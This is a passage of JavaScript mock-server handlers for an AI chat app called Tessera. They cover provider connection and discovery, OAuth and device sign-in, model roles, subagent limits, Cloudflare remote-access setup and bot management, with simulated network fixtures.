    // In several messages of a chat and its name; else what has some of them, a short word only as itself.
    const some = words.length > 1 ? find(entryText, {}, true, (w) => w.length <= 3) : [], whole = some.filter((h) => h.held === worth(words));
    if (whole.length) return sent(whole);
    const printed = find((e) => (e.kind === 'tool_result' ? textOf(e.content) : ''), { output: true });
    return printed.length ? sent(printed) : sent(some).map((h) => ({ ...h, partial: true }));
  },
  search_notes(p) {
    const words = searchWords(p.query);
    if (!words.length) return [];
    return [...state.notes.values()].filter((n) => words.every((w) => hasWord(`${n.title}\n${n.content}`, w)) && words.some((w) => hasWord(n.content, w)))
      .sort((a, b) => b.updated_at - a.updated_at).map((n) => ({ id: n.id, snippet: markedLine(n.content, words) }));
  },

  list_providers(p = {}) {
    if (p.refresh) {
      state.modelDiscovery ??= { at: new Map(), calls: new Map(), pending: new Map() };
      for (const prov of state.providers.filter((x) => x.authenticated && x.kind !== 'claude_code')) {
        const d = state.modelDiscovery, last = d.at.get(prov.id) ?? 0;
        const local = prov.auth === 'none' || prov.id === 'local';
        if (!local && now() - last < 60_000) continue;
        d.at.set(prov.id, now());
        d.calls.set(prov.id, (d.calls.get(prov.id) ?? 0) + 1);
        if (d.pending.has(prov.id)) {
          prov.models = d.pending.get(prov.id).map((m) => ({ ...mkModel(prov.id, m.id, m.name ?? m.id, 131072, 8192, false, false),
            facts: { sources: { context_window: { source: 'provider', checked_at: now() } } }
          }));
          d.pending.delete(prov.id);
          broadcast({ type: 'providers_changed' });
        }
      }
    }
    return markRoom(markSmall(markFast(state.providers))).map(prov => ({ ...prov, models: prov.models.map(m => {
      const fixture = USAGE_FIXTURE_MODELS.find(f => f.provider === prov.id && f.model === m.id);
      if (!m.facts || !fixture) return m;
      const custom = settingsState().prices.get(`${prov.id}/${m.id}`);
      const priceOrigin = custom ? {source:'custom'} : {source:'catalog', checked_at:now()};
      return { ...m, facts: { ...m.facts, price:custom ?? fixture.price, fast_price:custom ?? fixture.fastPrice,
        sources: { ...m.facts.sources, price:priceOrigin, fast_price:priceOrigin } } };
    }) }));
  },
  // Test fixture: change the provider inventory without changing the client list.
  mock_model_inventory(p) {
    const prov = findProvider(need(p, 'provider'));
    state.modelDiscovery ??= { at: new Map(), calls: new Map(), pending: new Map() };
    if (p.models) state.modelDiscovery.pending.set(prov.id, p.models);
    if (p.expire) state.modelDiscovery.at.delete(prov.id);
    return { calls: state.modelDiscovery.calls.get(prov.id) ?? 0 };
  },
  save_provider(p) {
    const spec = need(p, 'spec');
    const id = String(spec.id ?? '').trim();
    if (!/^[a-z0-9][a-z0-9._-]*$/i.test(id)) throw badRequest('Provider id must be letters, digits, ".", "_" or "-"');
    const kind = oneOf(spec.kind, KINDS, 'provider kind');
    const existing = state.providers.find((x) => x.id === id);
    if (typeof spec.api_key === 'string' && spec.api_key) state.providerKeys.set(id, spec.api_key);
    const hasKey = state.providerKeys.has(id);
    const auth = kind === 'openai_codex' ? 'oauth' : kind === 'openai_chat' && !hasKey ? 'none' : 'api_key';
    let models = (Array.isArray(spec.models) ? spec.models : []).filter((m) => m?.id).map((m) => mkModel(
      id, String(m.id), String(m.name || m.id), Number(m.context_window) || 131_072, Number(m.max_output) || 8_192, !!m.reasoning, !!m.vision));
    if (spec.discover && !models.length) models = inventModels(id, kind);
    const authenticated = auth === 'none' || hasKey || (auth === 'oauth' && !!existing?.authenticated);
    const info = {
      id, name: String(spec.name || id), kind, base_url: String(spec.base_url ?? ''), authenticated, auth,
      ...(authenticated && existing?.account ? { account: existing.account } : {}), models,
    };
    if (existing) state.providers[state.providers.indexOf(existing)] = info;
    else state.providers.push(info);
    broadcast({ type: 'providers_changed' });
    return info;
  },
  /** Tried first, added only when an AI answers there (engine/connect.rs): same results, same sentences. */
  async connect_provider(p) {
    const spec = need(p, 'spec');
    const typed = String(spec.base_url ?? '').trim();
    let url;
    try {
      if (!typed || /\s/.test(typed)) throw new Error();
      url = new URL(/^\w+:\/\//.test(typed) ? typed : `http://${typed}`);
      if (!/^https?:$/.test(url.protocol)) throw new Error();
    } catch {
      throw badRequest('Type an address like 192.168.1.20:11434.');
    }
    await sleep(state.connectDelay ?? 250);
    const miss = (result, message) => ({ result, message });
    const key = String(spec.api_key ?? '').trim();
    const hosted = { 'openrouter.ai': ['openrouter', 'OpenRouter', 'openai_chat', '/api/v1'], 'api.openai.com': ['openai', 'OpenAI', 'openai_responses', '/v1'], 'api.anthropic.com': ['anthropic', 'Anthropic', 'anthropic', ''] }[url.hostname];
    const M = (id, name) => mkModel('', id, name, 131_072, 8_192, true, false);
    const own = /^(localhost|127\.|10\.|192\.168\.|[\w-]+(\.local)?$)/.test(url.hostname);
    let found = null;
    if (hosted) {
      if (state.offline) return miss('silent', 'Nothing answers at that address.');
      if (!key) return miss('needs_key', 'This service asks for an API key.');
      if (/wrong/.test(key)) return miss('key_refused', 'That key was not accepted.');
      found = { id: hosted[0], name: hosted[1], kind: hosted[2], base_url: `https://${url.host}${hosted[3]}`,
        models: hosted[0] === 'openrouter' ? [M('z-lab/z-9', 'Z 9'), M('openrouter/auto', 'Auto Router'), M('google/gemma-4', 'Gemma 4')] : inventModels(hosted[0], hosted[2]) };
    } else {
      // What stands on the network of the tests: address → what answers there.
      const place = {
        '192.168.1.20:11434': { server: 'Ollama', models: [M('llama4:8b', 'llama4:8b'), M('gemma4:4b', 'gemma4:4b')], loaded: 'gemma4:4b' },
        '192.168.1.42:1234': { server: 'LM Studio', models: [M('qwen3-30b-a3b', 'Qwen3 30B A3B')] },
        '127.0.0.1:11434': { server: 'Ollama', models: [M('qwen3:8b', 'Qwen3 8B'), M('gemma3:4b', 'Gemma 3 4B')] },
        '192.168.1.10:8000': { server: 'vLLM', models: [M('mistral-5', 'Mistral 5'), M('mistral-5-small', 'Mistral 5 Small')], key: 'let-me-in' },
        '192.168.1.5:11434': { server: 'Ollama', models: [] },
        '192.168.1.1': { web: true },
      }[url.host];
      if (!place) return miss('silent', 'Nothing answers at that address.');
      if (place.web) return miss('not_ai', 'Something answers at that address, but it is not an AI.');
      if (place.key && key !== place.key) return key ? miss('key_refused', 'That key was not accepted.') : miss('needs_key', 'This service asks for an API key.');
      if (!place.models.length) return miss('no_models', 'It answers, but it has no model yet. Add one there first.');
      const here = /^(127\.|localhost)/.test(url.hostname);
      found = { id: here ? place.server.toLowerCase().replace(/ /g, '-') : `${place.server.toLowerCase().replace(/ /g, '-')}-${url.hostname.split('.').pop()}`,
        name: here || !own ? place.server : `${place.server} on ${url.host}`, kind: 'openai_chat', base_url: `http://${url.host}/v1`, models: place.models, loaded: place.loaded };
    }
    const known = state.providers.find((x) => x.base_url.replace(/\/+$/, '') === found.base_url);
    const id = spec.id || known?.id || found.id;
    if (key) state.providerKeys.set(id, key);
    const info = { id, name: spec.name || known?.name || found.name, kind: hosted ? found.kind : spec.kind, base_url: found.base_url, authenticated: true, auth: key ? 'api_key' : 'none',
      models: found.models.map((m) => ({ ...m })) };
    if (known) state.providers[state.providers.indexOf(known)] = info;
    else state.providers.push(info);
    const model = found.loaded ?? info.models[0].id;
    state.serverInfo.default_model ??= { provider: id, model };
    broadcast({ type: 'providers_changed' });
    return { result: 'connected', message: '', provider: info, model };
  },
  remove_provider(p) {
    const prov = findProvider(need(p, 'id'));
    state.providers = state.providers.filter((x) => x !== prov);
    state.providerKeys.delete(prov.id);
    // (What was set for new chats and the other roles goes on naming its models, as on a real server.)
    broadcast({ type: 'providers_changed' });
    return null;
  },
  start_sign_in(p) { // SIGN-IN: engine/signin.rs, one attempt per account
    if (state.signIns.legacy) throw badRequest('invalid request: unknown variant `start_sign_in`');
    const prov = findProvider(need(p, 'provider'));
    if (prov.kind !== 'openai_codex') throw badRequest(`\`${prov.id}\` does not use browser sign-in`);
    const g = state.signIns;
    g.asked.push({ ...p });
    const was = g.going.get(prov.id);
    const same = p.id && was?.s.id === p.id && was.s.state === 'waiting' ? was : null;
    const why = g.next ?? (state.offline && p.way !== 'browser' ? 'offline' : null);
    const by = p.way === 'browser' && !(p.here && g.taken) ? 'browser' : 'code';
    if (why && by === 'code') {
      g.next = null;
      const s = { id: same?.s.id ?? '', provider: prov.id, state: 'failed', left_ms: 0, why, message: SIGN_IN_SAYS[why] };
      if (same) same.s = s;
      return s;
    }
    const a = same ?? { s: { id: crypto.randomUUID(), provider: prov.id, state: 'waiting' }, state: crypto.randomUUID() };
    a.until = Date.now() + 15 * 60_000;
    if (by === 'browser') a.s.url = `http://127.0.0.1:${PORT}/oauth/authorize?state=${a.state}&port=${p.port ?? 1455}`;
    else Object.assign(a.s, { code: `QX7T-4MP${'LKRW'[g.codes++ % 4]}`, code_url: `http://127.0.0.1:${PORT}/codex/device` });
    if (!same) {
      if (was) g.replaced = was.s.id;
      g.going.set(prov.id, a);
      if (!g.hold) later(10_000, () => g.going.get(prov.id) === a && a.s.state === 'waiting' && signInEnds(prov.id, { state: 'signed_in' }));
    }
    return signInShown(a);
  },
  get_sign_in(p) {
    const a = [...state.signIns.going.values()].find((x) => x.s.id === need(p, 'id'));
    return a ? signInShown(a) : { id: p.id, provider: '', state: 'gone', left_ms: 0, ...(state.signIns.replaced === p.id ? { why: 'replaced' } : {}) };
  },
  answer_sign_in(p) {
    const a = [...state.signIns.going.values()].find((x) => x.s.id === need(p, 'id'));
    if (!a) return { id: p.id, provider: '', state: 'gone', left_ms: 0 };
    const said = new URLSearchParams(String(p.answer).split('?').pop());
    if (said.get('state') !== a.state) throw badRequest('That address belongs to another sign-in.');
    signInEnds(a.s.provider, said.get('code') ? { state: 'signed_in' } : { state: 'failed', why: 'cancelled' });
    return signInShown(a);
  },
  cancel_sign_in(p) {
    for (const [id, a] of state.signIns.going) if (a.s.id === p.id) state.signIns.going.delete(id);
    return null;
  },
  start_oauth(p) {
    const prov = findProvider(need(p, 'provider'));
    // Claude accounts sign in through Claude Code itself, never here (its hint says how).
    if (prov.kind === 'claude_code') throw badRequest(prov.id === 'claude-code' ? claudeCodeInfo().hint : claudeAccountInfo(prov).hint);
    if (prov.auth !== 'oauth') throw badRequest(`Provider ${prov.id} does not use OAuth`);
    if (state.offline) throw new RpcError('internal', 'error sending request for url (https://auth.openai.com/api/accounts/deviceauth/usercode)');
    const old = state.oauthTimers.get(prov.id);
    if (old) { clearTimeout(old); miscTimers.delete(old); }
    state.oauthTimers.set(prov.id, later(10_000, () => {
      state.oauthTimers.delete(prov.id);
      if (!state.providers.includes(prov)) return;
      markSignedIn(prov);
      broadcast({ type: 'notice', session_id: null, level: 'info', message: `Signed in to ${oauthLabel(prov)} as you@example.com` });
    }));
    return {
      url: 'https://auth.openai.com/codex/device',
      instructions: 'Open https://auth.openai.com/codex/device on any device, sign in to ChatGPT, and enter the code QX7T-4MPL. This finishes automatically.',
      auto_complete: true,
      user_code: 'QX7T-4MPL',
    };
  },
  complete_oauth(p) {
    const prov = findProvider(need(p, 'provider'));
    if (!String(p.input ?? '').trim()) throw badRequest('Paste the redirected URL or the code');
    markSignedIn(prov);
    return prov;
  },
  logout(p) {
    const prov = findProvider(need(p, 'provider'));
    const timer = state.oauthTimers.get(prov.id);
    if (timer) { clearTimeout(timer); miscTimers.delete(timer); state.oauthTimers.delete(prov.id); }
    state.providerKeys.delete(prov.id);
    if (prov.auth !== 'none') prov.authenticated = false;
    delete prov.account;
    broadcast({ type: 'providers_changed' });
    return null;
  },
  set_default_model(p) {
    const m = modelRef(need(p, 'model'));
    const prov = findProvider(m.provider);
    if (!prov.models.some((x) => x.id === m.model)) throw notFound(`Model not found: ${m.provider}/${m.model}`);
    state.serverInfo.default_model = m;
    picked(prov);
    broadcast({ type: 'providers_changed' });
    return null;
  },
  set_model_small(p) { // engine/small.rs: kept per model whether or not it's listed; "auto" removes it
    const provider = String(need(p, 'provider')).trim();
    const model = String(need(p, 'model')).trim();
    if (!provider || !model || provider.includes('/')) throw badRequest('name the model as a provider id and a model id');
    const mode = oneOf(need(p, 'mode'), ['auto', 'on', 'off'], 'small model mode');
    if (mode === 'auto') state.smallModes.delete(`${provider}/${model}`);
    else state.smallModes.set(`${provider}/${model}`, mode);
    broadcast({ type: 'providers_changed' });
    return null;
  },
  set_model_room(p) { // engine/fit.rs: kept per model; open chats on it use it at once
    return setModelSize(p, state.modelRooms, (n) => n === 0 || n >= 8_192, 'a chat needs room for at least 8,192 tokens');
  },
  set_model_reply(p) {
    const prov = state.providers.find((x) => x.id === String(need(p, 'provider')).trim());
    if (!prov || !ownServer(prov)) throw badRequest("only models on your own server take a reply length; this one's service decides it");
    return setModelSize(p, state.modelReplies, (n) => n >= 1_024, 'a reply needs at least 1,024 tokens');
  },

  get_model_roles() {
    return modelRoles();
  },
  // engine/subagents.rs: how many subagents work at once; more open at once, fewer as running ones finish.
  get_helpers() {
    const s = state.slots;
    return { enabled: s.enabled, at_once: s.max, default: MAX_SUBAGENTS, max: HELPER_MAX, steps: s.steps, minutes: s.minutes, capacity: s.capacity };
  },
  set_helpers(p) {
    const whole = (v, what) => {
      const n = Number(v);
      if (!Number.isInteger(n) || n < 0 || n > HELPER_MAX) throw badRequest(`${what} must be a whole number from 1 to ${HELPER_MAX}, or 0 for no limit`);
      return n;
    };
    const s = state.slots;
    const at = whole(need(p, 'at_once'), 'Helpers working at once');
    const steps = p.steps == null ? s.steps : whole(p.steps, 'Steps for each helper');
    const minutes = p.minutes == null ? s.minutes : whole(p.minutes, 'Minutes for each helper');
    Object.assign(s, { max: at, enabled: p.enabled ?? at !== 0, steps, minutes });
    pumpSlots(s);
    return handlers.get_helpers();
  },
  set_chat_helpers(p) {
    const rec = getRec(p);
    if (rec.info.kind === 'subagent') throw badRequest("helpers can't start helpers; set the limits on the chat that started it");
    const limits = need(p, 'limits') ?? {};
    const own = {};
    for (const [key, what] of [['at_once', 'Helpers working at once'], ['steps', 'Steps for each helper'], ['minutes', 'Minutes for each helper']]) {
      if (limits[key] == null) continue;
      const n = Number(limits[key]);
      if (!Number.isInteger(n) || n < 0 || n > HELPER_MAX) throw badRequest(`${what} must be a whole number from 1 to ${HELPER_MAX}, or 0 for no limit`);
      own[key] = n;
    }
    if (Object.keys(own).length) rec.info.helper_limits = own;
    else delete rec.info.helper_limits;
    emitSession(rec);
    pumpSlots(state.slots);
    return rec.info;
  },
  set_model_role(p) {
    let role = String(need(p, 'role')).trim();
    if (role === 'fast') role = 'utility';
    if (!/^[a-z][a-z0-9_-]*$/i.test(role)) throw badRequest('a role name is letters, digits, "-" or "_"');
    const value = p.model == null ? '' : String(p.model).trim();
    if (!value) {
      if (role === 'default') state.serverInfo.default_model = null;
      state.roles.delete(role);
      broadcast({ type: 'providers_changed' });
      return modelRoles();
    }
    if (value.startsWith('@')) {
      const target = value.slice(1) === 'fast' ? 'utility' : value.slice(1);
      if (!BUILTIN_ROLES.some(([n]) => n === target) && !state.roles.has(target)) throw badRequest(`no role called @${target}`);
      // Refuse cycles (a role naming itself, directly or through others).
      const seen = new Set([role]);
      for (let at = target; at;) {
        if (seen.has(at)) throw badRequest(`@${role} can't follow @${target}: that goes round in a circle`);
        seen.add(at);
        const next = at === 'default' ? null : state.roles.get(at);
        at = next && next.startsWith('@') ? (next.slice(1) === 'fast' ? 'utility' : next.slice(1)) : null;
      }
    } else {
      const m = parseRef(value);
      const prov = state.providers.find((x) => x.id === m.provider);
      if (!prov || !prov.models.some((x) => x.id === m.model)) throw badRequest(`no model \`${value}\``);
      if (role === 'default') state.serverInfo.default_model = m;
      picked(prov);
    }
    if (role !== 'default') state.roles.set(role, value);
    broadcast({ type: 'providers_changed' }); // like the engine: other devices refresh
    return modelRoles();
  },

  setup_status() {
    const dm = state.serverInfo.default_model;
    const prov = dm ? state.providers.find((x) => x.id === dm.provider) : null;
    const known = !!prov?.models.some((m) => m.id === dm.model);
    return {
      completed: state.setupCompleted,
      has_model: known && prov.authenticated, // a default model that can actually answer
      ...(known ? { default_model: { ...dm } } : {}),
      web_search: state.webSearch.search,
      voice: !!state.voice.enabled,
      remote: state.remote.urls.length > 0,
      devices: state.devices.filter((d) => !d.name.startsWith('Terminal (this machine)')).length,
      sandbox: settingsState().kernel.status, // sandbox::describe(), as in get_security
      server_name: state.serverInfo.name,
      lan: state.lan,
      bind: state.legacySettings ? undefined : state.bind,
      restart_needed: state.bind !== state.boundAt,
      e2ee_required: true,
      permission: settingsState().security.default_permission ?? 'ask',
    };
  },
  set_server_bind(p) {
    const bind = String(need(p, 'bind')).trim();
    const m = /^(127\.0\.0\.1|0\.0\.0\.0|\[::1\]|\[::\]):(\d{1,5})$/.exec(bind);
    if (!m || +m[2] < 1 || +m[2] > 65535) throw badRequest('bind must be 127.0.0.1:<port> (this computer) or 0.0.0.0:<port> (the network)');
    state.bind = bind;
    if (!state.fixedDoor && state.boundAt.split(':').pop() === m[2]) movedTo(bind);
    return handlers.setup_status();
  },
  complete_setup() {
    state.setupCompleted = true;
    return null;
  },
  // ── the user's own Claude Code (engine/claude_code.rs) ──
  claude_code_status(p, conn) { // `provider`: another Claude account (accounts.rs); default the usual one
    const id = typeof p.provider === 'string' && p.provider ? p.provider : 'claude-code';
    if (id === 'claude-code') return claudeSetupInfo({ ...claudeCodeInfo(), provider: 'claude-code' }, conn);
    const prov = state.providers.find((x) => x.id === id && x.kind === 'claude_code');
    if (!prov) throw notFound(`no Claude account \`${id}\``);
    if (p.refresh && state.claudeAccountsReady?.has(id)) markClaudeAccount(prov, true);
    return claudeSetupInfo(claudeAccountInfo(prov), conn);
  },
  claude_setup: (p, conn) => claudeSetupStart(p, conn),
  // ── accounts (accounts.rs): more ChatGPT sign-ins and Claude accounts, each with the user's name ──
  add_account(p) {
    const kind = oneOf(p.kind, [...KINDS, 'claude_code'], 'provider kind');
    const name = String(p.name ?? '').replace(/\s+/g, ' ').trim().slice(0, 40);
    if (!name) throw badRequest('give the account a name, such as Work');
    if (kind !== 'openai_codex' && kind !== 'claude_code') throw badRequest('only ChatGPT and Claude subscriptions take more accounts; add another service with its own key');
    if (state.providers.filter((x) => x.kind === kind).length >= 8) throw badRequest('8 accounts of one kind at most; remove one first');
    if (kind === 'claude_code' && claudeCodeState === 'missing') throw badRequest(claudeCodeInfo().hint);
    const base = kind === 'openai_codex' ? 'openai-codex' : 'claude-code';
    const slug = name.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '').slice(0, 24).replace(/-$/, '');
    const stem = slug ? `${base}-${slug}` : base;
    let id = stem;
    for (let n = 2; id === base || state.providers.some((x) => x.id === id); n++) id = `${stem}-${n}`;
    const info = {
      id, name: accountLabel(kind, name), kind, base_url: kind === 'openai_codex' ? 'https://chatgpt.com/backend-api/codex' : '',
      authenticated: false, auth: 'oauth',
      models: kind === 'openai_codex'
        ? inventModels(id, kind)
        : [mkModel(id, 'opus', 'Opus (latest)', 200_000, 64_000, true, true), mkModel(id, 'sonnet', 'Sonnet (latest)', 200_000, 64_000, true, true), mkModel(id, 'haiku', 'Haiku (latest)', 200_000, 64_000, true, true)],
    };
    state.providers.push(info);
    broadcast({ type: 'providers_changed' });
    return info;
  },
  rename_provider(p) {
    const prov = findProvider(need(p, 'id'));
    const name = String(p.name ?? '').replace(/\s+/g, ' ').trim().slice(0, 60);
    if (!name) throw badRequest('give it a name');
    prov.name = accountLabel(prov.kind, name);
    broadcast({ type: 'providers_changed' });
    return prov;
  },
  get_accounts() {
    return { continue_on_next: !!state.accountsContinue };
  },
  set_accounts(p) {
    state.accountsContinue = !!p.continue_on_next;
    return { continue_on_next: state.accountsContinue };
  },
  // ── end of accounts ──
  get_guide(p) { // engine guides.rs: the plain pages in docs/help, and the terms, privacy and licences at the repo's top
    const files = {
      'how-do-i': ['How do I …?', 'help/how-do-i.md'],
      security: ['How Tessera keeps you safe', 'help/safety.md'],
      'remote-access': ['Reaching Tessera from anywhere', 'help/anywhere.md'],
      'claude-code': ['Your Claude subscription', 'help/claude.md'],
      machines: ['Letting agents use your computers', 'help/computers.md'],
      notifications: ['Notifications', 'help/notifications.md'],
      voice: ['Talking with Tessera', 'VOICE.md'],
      windows: ['Tessera on Windows', 'help/windows.md'],
      'windows-start': ['Tessera on Windows', 'help/windows.md'],
      terms: ['Terms of use', '../TERMS.md'],
      privacy: ['Privacy', '../PRIVACY.md'],
      licences: ['Open-source licences', '../THIRD_PARTY_NOTICES.md'],
    };
    const name = String(need(p, 'name'));
    const g = files[name];
    if (!g) throw notFound(`no guide \`${name}\``);
    const file = path.join(path.dirname(fileURLToPath(import.meta.url)), '../../../../docs', g[1]);
    return { name, title: g[0], markdown: fs.readFileSync(file, 'utf8') };
  },
  async detect_local_models() {
    await sleep(1200); // probing localhost ports
    if (state.noLocalModels) return state.providers;
    if (!state.providers.some((x) => x.id === 'ollama')) {
      state.providers.push({
        id: 'ollama', name: 'Ollama (this computer)', kind: 'openai_chat', base_url: 'http://127.0.0.1:11434/v1',
        authenticated: true, auth: 'none', found: true,
        models: [
          mkModel('ollama', 'qwen3:8b', 'Qwen3 8B', 40_960, 8_192, true, false),
          mkModel('ollama', 'gemma3:4b', 'Gemma 3 4B', 131_072, 8_192, false, true),
        ],
      });
    }
    if (!state.providers.some((x) => x.id === 'lm-studio-42')) {
      state.providers.push({
        id: 'lm-studio-42', name: 'LM Studio on 192.168.1.42:1234', kind: 'openai_chat', base_url: 'http://192.168.1.42:1234/v1',
        authenticated: true, auth: 'none', found: true,
        models: [mkModel('lm-studio-42', 'qwen3-30b-a3b', 'Qwen3 30B A3B', 32_768, 8_192, true, false)],
      });
    }
    broadcast({ type: 'providers_changed' });
    return state.providers;
  },

  async cloudflare_zones(p) {
    const token = need(p, 'token');
    checkCfToken(token);
    await sleep(600);
    return CF_ZONES.map((z) => ({ ...z, zero_trust: !/nozt/i.test(String(token)) }));
  },
  async cloudflare_setup(p) {
    const token = need(p, 'token'); // used once, never stored
    const zoneId = String(need(p, 'zone_id'));
    const hostname = String(need(p, 'hostname')).trim().replace(/\.+$/, '').toLowerCase();
    checkCfToken(token);
    if (state.remote.tunnel) throw badRequest('remote access through Cloudflare is already set up; remove it first to change it');
    if (state.cloudflareBusy) throw new RpcError('busy', 'a Cloudflare setup is already running');
    const zone = CF_ZONES.find((z) => z.id === zoneId);
    if (!zone) throw badRequest("that domain isn't available to this token");
    if (!(hostname === zone.name || hostname.endsWith(`.${zone.name}`)) || /[\s/]/.test(hostname)) {
      throw badRequest(`the address must be on ${zone.name}, e.g. tessera.${zone.name}`);
    }
    const st = state;
    st.cloudflareBusy = true;
    try {
      await cfSteps(CF_SETUP_STEPS(hostname), /nozt/i.test(String(token)) ? 0 : hostname.includes('fail') ? 4 : -1);
    } finally {
      st.cloudflareBusy = false;
    }
    const r = st.remote;
    const url = `https://${hostname}`;
    if (!r.urls.includes(url)) r.urls.push(url);
    const headers = new Map(r.headers);
    headers.set('CF-Access-Client-Id', `${hex(16)}.access`);
    headers.set('CF-Access-Client-Secret', hex(32));
    r.headers = [...headers];
    r.tunnel = { hostname, tunnel_id: crypto.randomUUID(), key_expires_at: Math.floor(now() / 1000) + KEY_LIFETIME };
    broadcast({ type: 'server_route_changed' });
    return remoteStatus();
  },
  async cloudflare_renew(p = {}) {
    const tunnel = state.remote.tunnel;
    if (!tunnel) throw badRequest("remote access through Cloudflare isn't set up");
    const token = String(p.token ?? '').trim();
    if (token) {
      checkCfToken(token);
      await sleep(500);
      if (/gone/i.test(token)) throw badRequest('Cloudflare no longer has the key Tessera made for your devices (it was deleted). Remove remote access and set it up again.');
    }
    tunnel.key_expires_at = Math.floor(now() / 1000) + KEY_LIFETIME;
    return remoteStatus();
  },
  get_server_route() {
    // Header values are credentials: the server gives them only to the apps' encrypted connections.
    throw new RpcError('unauthorized', "only the Tessera apps' own connections get the server's addresses");
  },
  retire_login(p = {}, conn) {
    const token = String(need(p, 'token')).trim();
    const old = tokenDevices.get(token);
    const dev = old && state.devices.find((d) => d.id === old);
    if (!dev || revokedTokens.has(token)) return null; // already gone
    if (old === conn?.deviceId || dev.browser) throw badRequest("that login isn't one of this device's earlier ones");
    const me = state.devices.find((d) => d.id === conn?.deviceId);
    if (me && dev.named) Object.assign(me, { name: dev.name, named: true });
    handlers.revoke_device({ id: old });
    return null;
  },
  async cloudflare_remove(p) {
    checkCfToken(need(p, 'token'));
    const st = state;
    const tunnel = st.remote.tunnel;
    if (!tunnel) throw badRequest("remote access through Cloudflare isn't set up");
    if (st.cloudflareBusy) throw new RpcError('busy', 'a Cloudflare setup is already running');
    st.cloudflareBusy = true;
    try {
      await cfSteps(CF_REMOVE_STEPS);
    } finally {
      st.cloudflareBusy = false;
    }
    const r = st.remote;
    r.urls = r.urls.filter((u) => u !== `https://${tunnel.hostname}`);
    r.headers = r.headers.filter(([k]) => k !== 'CF-Access-Client-Id' && k !== 'CF-Access-Client-Secret');
    r.tunnel = null;
    broadcast({ type: 'server_route_changed' });
    return remoteStatus();
  },
  remote_status() {
    return remoteStatus();
  },
  async set_web_access(p) {
    const on = !!need(p, 'on');
    const w = state.remote.web;
    if (on) {
      if (!w.available) throw badRequest('this server was built without the web app; install Tessera again on it with Node.js there (the installer then builds the web app too)');
      if (state.remote.tunnel && !w.door) {
        if (!String(p.token ?? '').trim()) throw badRequest('Cloudflare lets only the Tessera apps reach this server; letting browsers reach it needs a Cloudflare API token once (the same kind as for setting up remote access)');
        checkCfToken(p.token);
        await sleep(500);
        w.door = true;
      }
    }
    w.on = on;
    return remoteStatus();
  },
  mock_web_access(p) {
    const w = state.remote.web;
    if (p.available !== undefined) w.available = !!p.available;
    if (p.browsers !== undefined) {
      state.devices = state.devices.filter((d) => !d.browser);
      for (let i = 0; i < Number(p.browsers); i++) state.devices.push({ id: `dev_web_${i}`, name: `Firefox on Windows ${i + 1}`, created_at: Date.now() - 3600_000, last_seen: Date.now() - 60_000, notify: true, browser: true });
    }
    return webAccessStatus();
  },
  server_key() {
    return { key: MOCK_SERVER_KEY, fingerprint: MOCK_FINGERPRINT };
  },

  get_mosaics() {
    return state.mosaics;
  },
  save_mosaics(p) {
    if (mosaicsLatency && !p.here) return new Promise((r) => setTimeout(r, mosaicsLatency)).then(() => handlers.save_mosaics({ ...p, here: true }));
    const raw = need(p, 'layout');
    const layout = cleanMosaics(raw);
    if (layout.version !== state.mosaics.version) throw new RpcError('conflict', 'the layout changed on another device: fetch it and try again');
    if (raw.mosaics.length > 32 || raw.mosaics.some((m) => m.tiles.length > 48)) throw badRequest('too many mosaics or tiles');
    return setMosaics({ version: state.mosaics.version + 1, mosaics: layout.mosaics });
  },

  list_bots() {
    return state.bots;
  },
  save_bot(p) {
    const b = need(p, 'bot');
    if (typeof b !== 'object' || Array.isArray(b)) throw badRequest('bot must be an object');
    const id = String(b.id ?? '').trim();
    const existing = id ? botById(id) : null;
    if (id && !existing) throw notFound('This bot was deleted.');
    const name = String(b.name ?? '').trim();
    if (!name) throw badRequest('Bot name is required');
    const handle = normHandle(b.handle) || normHandle(name);
    if (!handle) throw badRequest('The handle needs at least one letter or digit');
    if (RESERVED_HANDLES.has(handle)) throw badRequest(`The handle @${handle} is reserved`);
    const others = state.bots.filter((x) => x !== existing);
    if (others.some((x) => x.handle === handle)) throw new RpcError('conflict', `The handle @${handle} is already taken`);
    const rawColor = String(b.color ?? '').trim().toLowerCase();
    const taken = new Set(others.map((x) => x.color));
    const color = /^#[0-9a-f]{6}$/.test(rawColor) ? rawColor
      : BOT_PALETTE.find((c) => !taken.has(c)) ?? BOT_PALETTE[hashStr(handle) % BOT_PALETTE.length];
    const tools = oneOf(b.tools ?? 'full', TOOL_PRESETS, 'tool preset');
    const t = now();
    const bot = {
      id: existing?.id ?? `bot_${hex(4)}`, name, handle, avatar: avatarOf(b.avatar, name), color,
      role: String(b.role ?? '').trim(), personality: String(b.personality ?? ''), instructions: String(b.instructions ?? ''),
      ...(b.model != null ? { model: modelRef(b.model) } : {}),
      ...(b.thinking != null ? { thinking: oneOf(b.thinking, THINKING, 'thinking level') } : {}),
      permission: permissionOf(b.permission ?? 'default'),
      tools,
      allowed_tools: tools === 'custom' ? uniq(strings(b.allowed_tools)) : [],
      ...(typeof b.cwd === 'string' && b.cwd.trim() ? { cwd: expandHome(b.cwd.trim()) } : {}),
      own_memory: b.own_memory !== false,
      share_user_profile: b.share_user_profile !== false,
      ...('personal' in state.memory && { knows_personal: typeof b.knows_personal === 'boolean' ? b.knows_personal : existing?.knows_personal ?? false }),
      can_message: uniq(strings(b.can_message).map((h) => (h === '*' ? '*' : normHandle(h))).filter(Boolean)),
      // Left out (an app that doesn't know it): what is set stays.
      ...(typeof b.askable === 'boolean' ? { askable: b.askable } : existing?.askable != null ? { askable: existing.askable } : {}),
      ...(state.serverInfo.bot_chat_access && { read_other_chats: typeof b.read_other_chats === 'boolean' ? b.read_other_chats : !existing ? false : existing.read_other_chats ?? (existing.own_memory !== (b.own_memory !== false) ? !existing.own_memory : undefined) }),
      created_at: existing?.created_at ?? t,
      updated_at: t,
    };
    if (existing) state.bots[state.bots.indexOf(existing)] = bot;
    else state.bots.push(bot);
    // Whoever may message it still may under its new name for mentions.
    if (existing && existing.handle !== handle) for (const x of state.bots) if (x.can_message.includes(existing.handle)) {
      x.can_message = x.can_message.map((h) => (h === existing.handle ? handle : h));
      broadcast({ type: 'bot_updated', bot: x });
    }
    broadcast({ type: 'bot_updated', bot });
    return bot;
  },
  delete_bot(p) {
    const id = String(need(p, 'id'));
    const bot = botById(id);
    if (!bot) throw notFound(`Bot not found: ${id}`);
    state.bots = state.bots.filter((x) => x !== bot);
    for (const job of state.jobs.filter((j) => j.bot_id === id && j.enabled)) { // its duties stay, switched off
      job.enabled = false;
      broadcast({ type: 'job_updated', job });
    }
    // Sessions keep their (now dangling) bot_id and members; the UI shows them as a deleted bot.
    broadcast({ type: 'bot_removed', id });
    return null;
